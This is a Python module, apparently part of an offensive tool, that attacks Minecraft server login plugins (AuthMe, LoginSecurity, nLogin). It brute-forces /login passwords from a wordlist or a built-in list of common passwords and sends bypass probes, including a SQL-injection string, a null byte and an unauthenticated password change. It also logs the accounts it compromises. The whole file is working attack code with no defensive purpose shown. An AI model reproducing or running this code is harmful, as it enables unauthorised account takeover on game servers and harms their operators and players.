#!/usr/bin/env python3
"""AuthMe / LoginSecurity / nLogin brute + known bypass probes."""

from __future__ import annotations

import asyncio
import logging
from pathlib import Path
from typing import Any, Dict, List, Optional

log = logging.getLogger("xylo.plugins.authme")

DEFAULT_WORDLIST = Path(__file__).resolve().parents[3] / "data" / "wordlists" / "default_pass.txt"


class AuthMeAttack:
    def __init__(self, protocol_client: Any, wordlist: Optional[Path] = None, concurrency: int = 4):
        self.client = protocol_client
        self.wordlist = wordlist or DEFAULT_WORDLIST
        self.concurrency = concurrency
        self.compromised: List[Dict[str, str]] = []

    async def run(self, username: str = "Bot", max_attempts: int = 50) -> Dict[str, Any]:
        passwords = self._load_wordlist(max_attempts)
        prompt = await self._detect_prompt()
        if not prompt:
            return {"status": "no_auth_prompt", "compromised": []}

        bypass = await self._bypass_probes()
        if bypass:
            self.compromised.append(bypass)
            return {"status": "bypass", "compromised": self.compromised}

        sem = asyncio.Semaphore(self.concurrency)
        tasks = [self._try(sem, username, pw) for pw in passwords]
        await asyncio.gather(*tasks)
        return {
            "status": "completed",
            "attempts": len(passwords),
            "compromised": self.compromised,
        }

    def _load_wordlist(self, limit: int) -> List[str]:
        if not self.wordlist.exists():
            return ["password", "123456", "admin", "minecraft", "qwerty", "letmein", "pass"]
        lines = [ln.strip() for ln in self.wordlist.read_text().splitlines() if ln.strip()]
        return lines[:limit]

    async def _detect_prompt(self) -> bool:
        try:
            msg = await self.client.wait_chat(timeout=3.0)
            if msg and any(k in msg.lower() for k in ("login", "register", "/login", "password")):
                return True
        except Exception:
            pass
        return False

    async def _bypass_probes(self) -> Optional[Dict[str, str]]:
        probes = [
            "/login ",
            '/login ""',
            "/login ' OR '1'='1",
            "/login admin",
            "/changepassword newpass newpass",
            "/login \x00",
        ]
        for p in probes:
            try:
                resp = await self.client.chat_and_wait(p, timeout=1.5)
                if resp and any(k in resp.lower() for k in ("success", "logged", "welcome")):
                    return {"method": "bypass", "payload": p, "response": resp[:200]}
            except Exception:
                pass
            await asyncio.sleep(0.15)
        return None

    async def _try(self, sem: asyncio.Semaphore, username: str, password: str) -> None:
        async with sem:
            try:
                cmd = f"/login {password}"
                resp = await self.client.chat_and_wait(cmd, timeout=1.5)
                if resp and any(k in resp.lower() for k in ("success", "logged in", "welcome")):
                    self.compromised.append({"user": username, "password": password})
                    log.info("auth success for %s", username)
            except Exception as e:
                log.debug("auth try: %s", e)
            await asyncio.sleep(0.2)
